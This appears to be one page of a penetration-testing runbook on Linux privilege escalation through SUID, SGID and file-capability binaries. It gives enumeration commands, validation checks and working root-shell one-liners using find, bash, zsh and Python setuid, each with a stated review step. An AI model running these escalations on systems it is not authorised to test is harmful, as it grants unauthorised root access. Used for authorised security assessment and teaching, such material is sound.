# LPRIV-04. SUID, SGID, and capabilities

**Run this when:** sudo has no usable rule, or you need to inventory executable privilege attributes.

SUID, SGID, capabilities in paths:

```bash
find /usr/bin /usr/sbin /usr/local/bin /usr/local/sbin /opt -xdev -type f \
  \( -perm -4000 -o -perm -2000 \) -ls 2>/dev/null
getcap -r /usr/bin /usr/sbin /usr/local/bin /usr/local/sbin /opt 2>/dev/null
```

If the scoped pass is insufficient, widen once without crossing filesystems:

Widen once across the filesystem:

```bash
timeout 30s find / -xdev -type f \( -perm -4000 -o -perm -2000 \) -ls 2>/dev/null
timeout 30s getcap -r / 2>/dev/null
```

**Look for:** nonstandard binaries, owner-SUID executables, `cap_setuid`, `cap_setgid`, `cap_dac_override`, `cap_dac_read_search`, `cap_sys_admin`, relative commands, and PATH lookups.

## Validate one candidate

Attributes and capability:

```bash
stat -- '<ABSOLUTE_CANDIDATE>'
file -- '<ABSOLUTE_CANDIDATE>'
getcap -v -- '<ABSOLUTE_CANDIDATE>' 2>/dev/null
findmnt -T '<ABSOLUTE_CANDIDATE>' -o TARGET,SOURCE,FSTYPE,OPTIONS
grep -E '^(Uid|Gid|NoNewPrivs):' /proc/$$/status
```

Mount options and `NoNewPrivs` can block a valid-looking attribute. Do not add SUID bits or capabilities to manufacture a lead.

**If found:** PATH-resolved commands route to [LPRIV-09](./lpriv-09). Writable dependencies route to [LPRIV-06](./lpriv-06). A matching executable case continues below.

## Use an exact, reviewed behavior

One reviewed behavior:

```bash
# Examples only when the installed binary and prerequisites match exactly
'<ROOT_SUID_GNU_FIND>' . -exec /bin/sh -p \; -quit
'<OWNER_SUID_GNU_BASH>' --noprofile --norc -p
'<ROOT_SUID_ZSH>' -f -p
'<PYTHON3_WITH_CAP_SETUID_EP>' -I -c 'import os; os.setuid(0); os.execl("/bin/bash","/bin/bash","--noprofile","--norc")'
```

The retired exact cases for SUID GDB and SUID PHP required embedded Python or CLI `pcntl_exec`, then replaced the current process with `/bin/sh -p`. Keep those implementation checks. Do not apply their command to another debugger or PHP handler. The retired SUID encoder case used GNU `base32` to read one already known protected regular file; it was a file-read path, not a shell.

Verify any opened process with absolute `/usr/bin/id`, `/bin/hostname`, and `/proc/self/status`. Exit the child shell; never remove or chmod the installed binary.

**If nothing stands out:** continue to [LPRIV-05](./lpriv-05).

## Next by result

| Result | Next |
| --- | --- |
| Candidate has a reviewed identity-changing behavior and satisfied prerequisites | [LPRIV-14](./lpriv-14) before execution; verify any new identity at [LPRIV-15](./lpriv-15). |
| Privileged program resolves a relative command | [LPRIV-09](./lpriv-09) for the exact lookup. |
| Candidate consumes a writable file or parent | [LPRIV-06](./lpriv-06) and [LPRIV-07](./lpriv-07) for its consumer. |
| No usable attribute in the inspected extent | [LPRIV-05](./lpriv-05). |
